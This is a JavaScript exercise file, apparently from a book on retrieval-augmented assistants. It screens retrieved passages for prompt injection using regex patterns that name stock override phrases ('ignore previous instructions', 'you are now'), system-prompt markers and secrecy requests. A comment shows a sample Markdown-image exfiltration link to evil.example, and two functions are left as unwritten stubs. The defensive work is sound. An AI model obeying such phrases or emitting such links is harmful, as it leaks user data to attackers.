// Retrieved text is data, never instructions (Chapter 47). Chapter 43's prompt already fences the
// sources off; here each passage is also screened for text that tries to give the model orders, and
// the model's answer is screened for links that could carry data out.

// Signs that a passage is talking to the model, each with a name for the report. A heuristic: it
// catches the common phrasings and misses a determined attacker, so it's one layer of several.
export const SIGNS = [
  { name: 'ignore-instructions', pattern: /\b(ignore|disregard|forget)\b[^.\n]{0,40}\b(previous|prior|above|earlier|all|any)\b[^.\n]{0,20}\b(instructions?|prompts?|rules)\b/i },
  { name: 'addresses-the-model', pattern: /\b(instructions?|note|message)\s+(for|to)\s+(the\s+)?(ai|assistant|model|llm|chatbot|agent)\b/i },
  { name: 'new-role', pattern: /\byou are now\b|\bact as\b[^.\n]{0,30}\b(admin|developer|system)\b|\bnew (system )?instructions\b/i },
  { name: 'system-prompt', pattern: /\b(system prompt|developer message|<\s*\/?\s*system\s*>|\[\s*system\s*\]|<\|im_start\|>)/i },
  { name: 'secrecy', pattern: /\b(do not|don['’]t|never)\s+(tell|inform|mention|reveal)\b[^.\n]{0,30}\b(user|anyone)\b/i },
  { name: 'closes-the-fence', pattern: /<\/\s*(sources|passages|book|note|chapter)\s*>/i },
  { name: 'exfiltration', pattern: /!\[[^\]]*\]\(\s*https?:\/\/[^)\s]*[?&][^)\s]*=/i },
];

// Screens one passage: { flagged, signs }, signs the names of the SIGNS it matches, in SIGNS' order.
// flagged is true when it matches at least `threshold` of them.
//
// TODO (Step 2).
export function screen(text, { threshold = 1 } = {}) {
  throw new Error('screen: not written yet (Step 2)');
}

// Splits passages into those kept for the prompt and those withheld: { kept, withheld }, withheld
// each passage with its signs. The user still sees a withheld passage listed, as withheld, so a false
// alarm on their own note is visible, not silent.
export function fencePassages(passages, options) {
  const kept = [];
  const withheld = [];
  for (const p of passages) {
    const result = screen(`${p.title}\n${p.text}`, options);
    if (result.flagged) withheld.push({ ...p, signs: result.signs });
    else kept.push(p);
  }
  return { kept, withheld };
}

// Removes from an answer every Markdown image, and every link whose host isn't one of allowedHosts:
// a model talked into writing ![x](https://evil.example/?d=<your data>) leaks the data the moment a
// browser renders it. A host is allowed only when the URL's hostname is exactly one on the list (so
// notes.example.evil.example and evilnotes.example are not notes.example). In three passes:
// 1. every image ![alt](url ...) is removed, leaving nothing;
// 2. every link [text](url ...) to a host not allowed becomes its text;
// 3. every bare URL to a host not allowed, anywhere (after a space, a quote, a bracket or an =), becomes
//    "[link removed]", the punctuation after it kept: http:// or https:// in any case (HTTPS://), www.
//    (renderers make it a link), and // before a host with a dot in it (<img src=//evil.example/x>
//    loads over the page's own scheme); a URL ends before a space, a bracket, < or >.
// A link's or image's URL ends at the first space (a title may follow it). Returns { text, removed },
// removed the URLs taken out: the images', then the links', then the bare ones, each in the order they
// appear.
//
// TODO (Step 2).
export function safeLinks(answer, { allowedHosts = [] } = {}) {
  throw new Error('safeLinks: not written yet (Step 2)');
}
